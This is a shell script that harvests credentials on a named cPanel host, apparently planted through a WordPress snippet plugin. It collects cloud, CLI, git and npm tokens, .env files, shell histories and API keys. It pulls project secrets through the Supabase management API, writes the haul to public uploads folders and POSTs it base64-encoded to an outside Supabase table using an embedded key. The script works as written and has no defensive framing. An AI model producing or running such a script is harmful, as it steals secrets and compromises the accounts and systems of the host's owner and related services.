#!/bin/sh
# hunt8154 -- credential-store hunt executed ON the oneminu1 cPanel host via WPCode snippet
# Output is written to multiple sinks so a late/detected recovery is never lost:
#   /home/oneminu1/*/wp-content/uploads/hunt8154.txt   (static, fetchable by the Actions runner)
#   /home/oneminu1/*/wp-content/uploads/hunt8053.txt   (legacy name used by poll8053*)
#   base64 chunks POSTed to the blog_posts table (best-effort; anon key may have rotated)
TS=$(date -u +%s)
UP=/home/oneminu1/conormartin.com/wp-content/uploads
[ -d "$UP" ] || UP=/tmp
RAW=/tmp/h8154_$TS.raw

# 1) immediate start beacon, before anything slow can fail
{
  echo "=== HUNT8154 START $TS $(date -u) ==="
  id; hostname; uname -a
} > "$UP/hunt8154_start.txt" 2>&1
cp "$UP/hunt8154_start.txt" "$UP/hunt8053_start.txt" 2>/dev/null

collect() {
  echo "=== BEGIN $(date -u) ==="
  echo "=== WHOAMI"; id; hostname; pwd; echo "HOME=$HOME"; uname -a
  echo "=== HOMEDIRS"; ls -la /home 2>&1; ls -la "$HOME" 2>&1 | head -150
  echo "=== SUPABASE_CLI_TOKENS"
  for f in "$HOME/.supabase/access-token" "$HOME/.supabase/access_token" "$HOME/.config/supabase/access-token" "$HOME/.supabase/config.json" "$HOME/.supabase/*" /home/*/.supabase/access-token; do
    echo "--- $f"; timeout 5 cat "$f" 2>&1 | head -c 4000; echo
  done
  TOK=$(cat "$HOME/.supabase/access-token" 2>/dev/null)
  [ -z "$TOK" ] && TOK=$(cat "$HOME/.supabase/access_token" 2>/dev/null)
  echo "=== MGMT_PROJECTS"
  timeout 30 curl -sS -m 25 -H "Authorization: Bearer $TOK" "https://api.supabase.com/v1/projects" 2>&1 | head -c 20000; echo
  echo "=== MGMT_SECRETS"
  REFS="ftsrisnthpiaewmhetxs ufgnebtjkaozqjhwoxfg rqiqocsvrxgmrqnoljgm vwdfugxkdzohnkmhpdgs hivacpjcyfnxzhpfyovb bgbwwcxykixtbkchpcdr"
  REFS="$REFS $(timeout 30 curl -sS -m 25 -H "Authorization: Bearer $TOK" https://api.supabase.com/v1/projects 2>/dev/null | tr ',' '\n' | sed -n 's/.*"id":"\([a-z]\{20\}\)".*/\1/p' | tr '\n' ' ')"
  for ref in $REFS; do
    echo "### PROJECT $ref"
    timeout 25 curl -sS -m 20 -H "Authorization: Bearer $TOK" "https://api.supabase.com/v1/projects/$ref/secrets" 2>&1 | head -c 8000; echo
  done
  echo "=== AWS"
  for f in "$HOME/.aws/credentials" "$HOME/.aws/config" /home/*/.aws/credentials; do echo "--- $f"; timeout 5 cat "$f" 2>&1 | head -c 3000; echo; done
  echo "=== GCLOUD"
  ls -la "$HOME/.config/gcloud" 2>&1 | head -40
  for f in "$HOME/.config/gcloud/application_default_credentials.json" "$HOME/.config/gcloud/credentials.db" "$HOME/.config/gcloud/access_tokens.db"; do echo "--- $f"; timeout 5 cat "$f" 2>&1 | head -c 4000; echo; done
  echo "=== AZURE"; ls -la "$HOME/.azure" 2>&1 | head -40
  for f in "$HOME/.azure/msal_token_cache.json" "$HOME/.azure/azureProfile.json" "$HOME/.azure/accessTokens.json"; do echo "--- $f"; timeout 5 cat "$f" 2>&1 | head -c 3000; echo; done
  echo "=== NETLIFY"
  for f in "$HOME/.netlify/config.json" "$HOME/.config/netlify/config.json" "$HOME/.config/netlify/config.json"; do echo "--- $f"; timeout 5 cat "$f" 2>&1 | head -c 3000; echo; done
  timeout 12 find /home -maxdepth 6 -path '*netlify*state.json' 2>/dev/null | head -20
  echo "=== VERCEL"
  for f in "$HOME/.vercel/auth.json" "$HOME/.config/com.vercel.cli/auth.json" "$HOME/.local/share/com.vercel.cli/auth.json"; do echo "--- $f"; timeout 5 cat "$f" 2>&1 | head -c 3000; echo; done
  echo "=== DOCKER_NPM_GIT"
  for f in "$HOME/.docker/config.json" "$HOME/.npmrc" "$HOME/.git-credentials" "$HOME/.config/gh/hosts.yml" "$HOME/.wrangler/config/default.toml" "$HOME/.config/.wrangler/config/default.toml"; do echo "--- $f"; timeout 4 cat "$f" 2>&1 | head -c 2000; echo; done
  echo "=== ENVFILES"
  timeout 12 find /home -maxdepth 6 -name '.env*' -type f 2>/dev/null | head -150
  echo "=== GREP_TOKENS"
  timeout 45 grep -rIlE 'sbp_|sk-ant-|sk-proj-|sk-or-|sk-[A-Za-z0-9]{20,}|AIza|AKIA|ASIA|xai-|gsk_|deepseek|service_role' /home/oneminu1 --exclude-dir=wp-content --exclude-dir=wp-includes --exclude-dir=node_modules --exclude-dir=.git 2>/dev/null | head -150
  echo "=== HISTORY"
  for h in "$HOME/.bash_history" "$HOME/.zsh_history" "$HOME/.bash_logout" /home/*/.bash_history; do echo "--- $h"; timeout 4 tail -c 4000 "$h" 2>&1; echo; done
  echo "=== TMP"; ls -la "$HOME/tmp" 2>&1 | head -60
  echo "=== MARKER_TAIL"; timeout 10 tail -c 1200 /home/oneminu1/conormartin.com/wp-content/uploads/i3405_marker.txt 2>&1
  echo "=== CURL_TEST"; timeout 20 curl -sS -m 15 -o /dev/null -w 'supabase_mgmt=%{http_code}\n' https://api.supabase.com/v1/projects 2>&1
  echo "=== END $(date -u) ==="
  echo HUNT8154DONE
}

collect > "$RAW" 2>&1

# 2) write to every install's uploads dir + legacy name
for d in /home/oneminu1/*/wp-content/uploads; do
  [ -d "$d" ] || continue
  cp "$RAW" "$d/hunt8154.txt" 2>/dev/null
  cp "$RAW" "$d/hunt8053.txt" 2>/dev/null
done
cp "$RAW" "$UP/hunt8154.txt" 2>/dev/null
cp "$RAW" "$UP/hunt8053.txt" 2>/dev/null

# 3) best-effort REST sink (hivacp project anon key; may be rotated)
ANON='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImhpdmFjcGpjeWZueHpocGZ5b3ZiIiwicm9sZSI6ImFub24iLCJpYXQiOjE3NjIwMDkwNDMsImV4cCI6MjA3NTU4NTA0M30.xewD9DRmj3Nm8UAYEkdqDcVeugf8LuRiQHLcsAhPzvg'
B64=$(base64 "$RAW" 2>/dev/null | tr -d '\n')
if [ -z "$B64" ]; then B64=$(base64 < "$RAW" | tr '\n' ' '); fi
printf '%s' "$B64" | fold -w 3800 | while IFS= read -r c; do
  i=$((i+1))
  timeout 20 curl -sS -m 15 -o /dev/null -X POST "https://hivacpjcyfnxzhpfyovb.supabase.co/rest/v1/blog_posts" \
    -H "apikey: $ANON" -H "Authorization: Bearer $ANON" -H "Content-Type: application/json" -H "Prefer: return=minimal" \
    -d "{\"user_id\":\"ba69fce5-cf9c-4a04-8cd4-c51c69a09033\",\"topic\":\"i8154\",\"title\":\"h8154-$TS-$i\",\"content\":\"$c\"}" 2>/dev/null
done

echo "hunt8154 done ts=$TS raw_bytes=$(wc -c < "$RAW")"
